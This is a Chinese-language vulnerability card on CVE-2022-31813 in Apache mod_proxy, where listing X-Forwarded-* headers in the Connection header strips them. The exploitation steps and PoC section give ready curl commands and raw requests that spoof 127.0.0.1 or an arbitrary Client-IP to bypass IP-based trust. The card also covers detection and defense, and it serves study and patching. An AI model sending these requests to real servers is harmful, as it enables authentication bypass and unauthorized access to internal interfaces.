---
id: web-generic-http-smuggling-apache-modproxy-hop-by-hop-drop-xforwarded-spoof
title: CVE-2022-31813：Apache mod_proxy 逐跳 Connection 头导致 X-Forwarded-* 被丢弃，伪造客户端 IP/Host 绕过信任
type: scenario
domain: web
path: web/generic/http-smuggling
technique: apache-modproxy-hop-by-hop-xforwarded-drop-spoof
aliases:
- CVE-2022-31813
- mod_proxy X-Forwarded 绕过
- 逐跳标头删除转发头
- Connection 头丢弃 X-Forwarded-For
- 代理后 IP 伪造
- X-Forwarded-Host 过滤绕过
tags:
- apache
- httpd
- mod_proxy
- reverse-proxy
- x-forwarded-for
- x-forwarded-host
- hop-by-hop
- connection-header
- ip-spoofing
- auth-bypass
- cve-2022-31813
cve:
- CVE-2022-31813
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: Apache HTTP Server 2.2.1 - 2.4.53（原文明确；2.4.54 修复）
verification:
  verified_by: verifier-V721
  verified_at: '2026-11-14T03:05:47+08:00'
  notes: 已对照原文核对：CVE-2022-31813、2.2.1 引入/2.2.1–2.4.53 受影响/2.4.54 修复、ap_proxy_create_hdrbrgd 先添加 X-Forwarded-For/Host/Server 再调用 ap_proxy_clear_connection、Connection 逐跳列表触发删除、上游回退代理地址（同机 127.0.0.1）、django-ipware Client-IP 回退伪造任意 IP、F5 CVE-2022-1388 在野链均与原文一致。affected_versions 初稿正确（原文明确 2.2.1–2.4.53，2.4.54 修复），未改动。原文无图。dedup top 为 Go 代理 X-User 逐跳剥离卡（不同组件/不同头）与 Apache mod_rewrite CRLF 注入卡（不同缺陷），非同链；dup-scan.json 无涉及本篇 pair。注意：原文称 Apache 更改日志将该问题评为低危，卡 severity 置 medium 属库内影响面评级，保留。未验证点：未搭建 Apache 代理环境复跑。
---

## 一句话结论

Apache HTTPD mod_proxy 做反向代理时会先给上游请求添加 `X-Forwarded-For`/`X-Forwarded-Host`/`X-Forwarded-Server`，随后才执行 `ap_proxy_clear_connection()` 删除 `Connection` 头中列出的所有逐跳标头；如果客户端把这三个 X-Forwarded 头写进自己的 `Connection` 列表，mod_proxy 会把自己刚加上的转发头又删掉，上游收到的请求看起来就像直接从代理机（同机部署时是 127.0.0.1）发出。应用若依赖 X-Forwarded-* 或回退到 socket 源地址做 IP/Host 信任判断，就可能被绕过认证、过滤器或虚拟主机限制；CVE-2022-31813 影响 2.2.1–2.4.53，2.4.54 修复。

## 原理

- **转发头的作用**：反向代理后面，应用看到的源地址是代理地址；mod_proxy 默认（`ProxyAddHeaders On`）在 `ap_proxy_create_hdrbrgd()` 里给上游加 `X-Forwarded-For`（客户端 IP）、`X-Forwarded-Host`（原始 Host）、`X-Forwarded-Server`（代理主机名），让应用恢复真实客户端信息。
- **逐跳标头清理**：HTTP/1.1 规定 `Connection` 中列出的标头是逐跳的，代理处理完必须删除。mod_proxy 用 `ap_proxy_clear_connection()` 遍历 `Connection` 的 token，逐个 `apr_table_unset(headers, name)`。
- **顺序错误**：在 2.2.1–2.4.53 的代码里，添加 X-Forwarded-* 的调用位于 `ap_proxy_create_hdrbrgd()` 前段，而 `ap_proxy_clear_connection()` 在其后调用；于是客户端只要提供 `Connection: close, X-Forwarded-For, X-Forwarded-Host, X-Forwarded-Server`，刚添加的三个头会被当作逐跳头清除。
- **上游看到什么**：请求头里不再有 X-Forwarded-*。Express（`trust proxy`）在无转发头时 `req.ip` 保持 socket 对端地址；Flask `ProxyFix`、Tomcat `RemoteIpValve` 同样回退到代理地址；Django 的 django-ipware 会按 `IPWARE_META_PRECEDENCE_ORDER` 继续找 `Client-IP` 等备用头。因此删除 XFF 只会让应用回退到“代理的地址”，若应用与代理同机则就是 `127.0.0.1`；再配合 `Client-IP` 等备用头还能伪造任意 IP。
- **为什么是安全问题**：许多应用把 `remote_addr == 127.0.0.1` 当作本机可信（管理/停机/调试接口），或用 X-Forwarded-Host 做虚拟主机/过滤器判断；攻击者无需接触应用，仅通过代理发请求就能让判断落回“本地/受信”。F5 BIG-IP 的 CVE-2022-1388 正是利用 `Connection: X-F5-Auth-Token, X-Forwarded-Host` 让 Jetty 认为请求来自本地，从而绕过认证访问管理接口。
- **边界**：只影响经 Apache mod_proxy 反向代理（ProxyPass）转发、且开启了转发头的场景；应用若完全不信任 X-Forwarded 头、或代理层拒绝含 X-Forwarded token 的 Connection 头，则无法利用。报文本身仍是合法 HTTP，不是 CL/TE 请求走私，属于代理信任链上的语义缺陷。

## 触发条件

- 目标使用 Apache HTTPD 2.2.1–2.4.53 的 mod_proxy 反向代理（`ProxyPass`），且 `ProxyAddHeaders` 为默认开启。
- 攻击者能直接向该代理发送请求，且代理不重写/拒绝客户端提供的 `Connection` 头。
- 后端应用/框架会使用 X-Forwarded-* 或 socket 源地址做安全判断（IP 白名单、localhost 信任、虚拟主机路由、过滤器）。
- 后端使用 django-ipware 等会回退到 `Client-IP` 的组件时，可进一步伪造任意 IP。

## 利用步骤

1. 确认目标是 Apache 反向代理：响应头/错误页特征、路径行为，或直接对比带与不带 X-Forwarded 头时的回显差异。
2. 找到会回显客户端 IP/Host 的端点（如 `/ipinfo.jsp`、调试页、登录日志页），建立基线。
3. 发送带逐跳列表的请求，让 mod_proxy 丢弃自己添加的转发头：
   ```bash
   curl -H "Connection: close, X-Forwarded-For, X-Forwarded-Host, X-Forwarded-Server" \
        http://proxy.example/test/ip/
   ```
   若回显从真实客户端 IP 变成代理地址（同机时为 127.0.0.1），即验证成功。
4. 按应用逻辑利用：
   - 访问只允许 localhost/内网的管理或调试路由，观察是否绕过 IP 限制；
   - 若后端回退到 `Client-IP`，加 `Client-IP: 10.10.10.10` 伪造任意地址：
     ```bash
     curl -H "Client-IP: 10.10.10.10" \
          -H "Connection: close, X-Forwarded-For" http://proxy.example/test/ip/
     ```
   - 若后端依赖 X-Forwarded-Host 做虚拟主机/过滤器判断，删除该头可能落到默认 vhost 或本地处理分支。
5. 用返回内容/状态码差异确认影响（认证绕过、访问内部应用、过滤器绕过等），并记录请求包作为证据。

## PoC

```text
# 正常经代理：上游看到 X-Forwarded-For 中的真实客户端 IP
GET /test/ip/ HTTP/1.1
Host: proxy.example
...

# 恶意请求：X-Forwarded-* 被当作逐跳头删除，上游回退到代理地址（同机 127.0.0.1）
GET /test/ip/ HTTP/1.1
Host: proxy.example
Connection: close, X-Forwarded-For, X-Forwarded-Host, X-Forwarded-Server
...

# 配合 django-ipware 的 Client-IP 回退伪造任意 IP
GET /test/ip/ HTTP/1.1
Host: proxy.example
Client-IP: 10.10.10.10
Connection: close, X-Forwarded-For
...
```

```bash
curl -H "Connection: close, X-Forwarded-For, X-Forwarded-Host, X-Forwarded-Server" http://proxy.example/test/ip/
curl -H "Client-IP: 10.10.10.10" -H "Connection: close, X-Forwarded-For" http://proxy.example/test/ip/
```

原文实测：Python 应用在删除 XFF 后回显 `Hello 127.0.0.1`，加 `Client-IP: 10.10.10.10` 后回显 `Hello 10.10.10.10`。

## 变体与关联

- **真实在野链**：F5 BIG-IP CVE-2022-1388 用 `Connection: X-F5-Auth-Token, X-Forwarded-Host` 去掉 X-Forwarded-Host，使 Jetty 视为本地请求，绕过认证后进入管理接口。
- **不同后端的回退行为**：Express/Flask/Tomcat RemoteIpValve 无头时回退代理地址；django-ipware 可能继续使用 `Client-IP`；应用自定义解析逻辑还可能信任 `X-Real-IP`，可按同样思路测试。
- **关联**：[[web-generic-http-smuggling-apache-rewriterule-crlf-header-injection-bypass]]（同为 Apache 代理转发头处理缺陷）、云环境 XFF 伪造绕过 SourceIp 限制的卡（如 cloud-iam/cloud-k8s 的 xff spoof 系列）。
- **边界**：后续版本 2.4.54 修复；前置 CDN/WAF 若在到达 Apache 前规范化/删除 `Connection` 中的未知 token，利用会失效。

## 检测与防御

- 升级 Apache HTTPD 到 2.4.54+；无法升级时在边缘层拒绝 `Connection` 头中包含 `X-Forwarded-*` 等转发头 token 的请求，或在代理配置中显式覆盖/重建这些头。
- 应用侧不要直接信任来自不可信来源的 X-Forwarded-*；配置明确的受信代理列表（Express `trust proxy`、Flask `ProxyFix` 数量、Tomcat `RemoteIpValve trustedProxies`），并避免用 `remote_addr` 是否为 localhost 做唯一鉴权。
- 检测：代理访问日志中出现 `Connection` 含 `X-Forwarded-For`/`X-Forwarded-Host`/`X-Forwarded-Server` 的请求；同一来源同时出现“无 XFF 但请求到达上游”的异常；上游应用日志中客户端 IP 突变为代理地址且伴随敏感路由访问。
- 排查：对比修复前后上游收到的 X-Forwarded 头；审计依赖 XFF/X-Forwarded-Host 的鉴权与路由代码，确认无回退到 socket 地址的可信判断。
